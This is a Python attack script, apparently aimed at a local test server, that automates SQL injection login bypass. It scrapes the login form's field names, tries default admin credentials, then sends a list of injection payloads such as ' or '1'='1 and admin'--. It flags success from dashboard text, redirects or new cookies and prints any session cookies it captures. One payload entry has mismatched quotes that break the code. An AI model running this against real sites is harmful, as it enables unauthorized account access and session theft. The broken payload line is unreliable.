import requests
import time
from urllib.parse import quote_plus
import json
import re

BASE_URL = 'http://127.0.0.1:3000/login'

# Common login form field names to test
field_combinations = [
    {'username', 'password'},
    {'user', 'pass'},
    {'email', 'password'},
    {'login', 'password'},
    {'userid', 'password'},
]

# Test payloads for SQL injection
bypass_payloads = [
    # Classic OR bypass
    {'user': "' or '1'='1", 'pass': "anything"},
    {'user': "admin'--", 'pass': ''},
    {'user': "' or 1=1--", 'pass': 'x'},
    # With different comment styles
    {'user': "admin'/*comment*/", 'pass': ''},
    {'user': "'/*', 'pass': "*/or'1'='1"},
    # UNION based
    {'user': "' union select 1,2--", 'pass': 'x'},
    # Boolean based
    {'user': "' or true--", 'pass': 'x'},
]

def test_login(data, fields=None):
    """Test login and analyze response deeply"""
    if not fields:
        fields = ['username', 'password']
    
    req_data = {}
    for field_name, val in zip(fields, data.values()):
        req_data[field_name] = val
    
    try:
        resp = requests.post(BASE_URL, data=req_data, timeout=5)
        return {
            'status': resp.status_code,
            'length': len(resp.content),
            'cookies': dict(resp.cookies),
            'headers': dict(resp.headers),
            'text': resp.text[:500],
            'redirect': resp.headers.get('location', ''),
            'contains_dashboard': 'dashboard' in resp.text.lower(),
            'contains_welcome': 'welcome' in resp.text.lower() or 'logged' in resp.text.lower(),
            'contains_admin': 'admin' in resp.text.lower()
        }
    except Exception as e:
        return {'error': str(e)}

def find_form_fields():
    """Try to discover actual form field names from page source"""
    try:
        resp = requests.get(BASE_URL, timeout=5)
        content = resp.text.lower()
        
        # Look for input name attributes
        pattern = r'<input[^>]+name=["\']([^"\']+)["\'][^>]*type=["\'](?:password|text|email)["\']'
        names = re.findall(pattern, content)
        
        if not names:
            pattern = r'name[\s=]+["\']([^"\']+)["\'][\s/>]*>'
            names = re.findall(pattern, content)
        
        # Also check for API/JSON structure
        if '"login"' in content or '"auth"' in content:
            print("[*] Possible JSON/API auth detected")
        
        return names[:2] if len(names) >= 2 else ['username', 'password']
    except:
        return ['username', 'password']

print("="*60)
print("SQL INJECTION LOGIN BYPASS - DETAILED ANALYSIS")
print("="*60)

# Step 1: Find form fields
print("\n[STEP 1] Discovering form field names...")
form_fields = find_form_fields()
print(f"[*] Detected field names: {form_fields}")

# Step 2: Test baseline (failed login)
print("\n[STEP 2] Testing baseline (invalid credentials)...")
baseline = test_login({form_fields[0]: 'invalid', form_fields[1]: 'wrong'}, fields=form_fields)
print(f"Baseline - Status: {baseline.get('status')}, Length: {baseline.get('length')}")
print(f"Cookies: {baseline.get('cookies')}")

# Step 3: Test known valid credentials (if any exist in scope)
print("\n[STEP 3] Testing common admin credential...")
admin_test = test_login({form_fields[0]: 'admin', form_fields[1]: 'admin'}, fields=form_fields)
print(f"Admin/admin - Status: {admin_test.get('status')}, Length: {admin_test.get('length')}")
print(f"Contains dashboard: {admin_test.get('contains_dashboard')}")

# Step 4: SQL Injection bypass attempts
print("\n[STEP 4] Testing SQL injection payloads...")
success_found = False

for payload in bypass_payloads:
    user_val, pass_val = list(payload.values())[0], list(payload.values())[1]
    result = test_login({form_fields[0]: user_val, form_fields[1]: pass_val}, fields=form_fields)
    
    # Check for authentication indicators
    is_success = (
        result.get('contains_dashboard', False) or
        result.get('contains_welcome', False) or
        result.get('contains_admin', False) or
        result.get('redirect') != '' or
        len(result.get('cookies', {})) > len(baseline.get('cookies', {}))
    )
    
    status_marker = "[SUCCESS]" if is_success else ""
    print(f"{status_marker} Payload: user='{user_val[:30]}...' pass='{pass_val}' | Status:{result['status']} Len:{result['length']}")
    
    if is_success:
        success_found = True
        print(f"  -> COOKIES: {result.get('cookies')}")
        print(f"  -> REDIRECT: {result.get('redirect')}")
        break

print("\n" + "="*60)
if success_found:
    print("[+] SQL INJECTION BYPASS FOUND!")
else:
    print("[-] No bypass found with tested payloads - may need deeper analysis")
print("="*60)

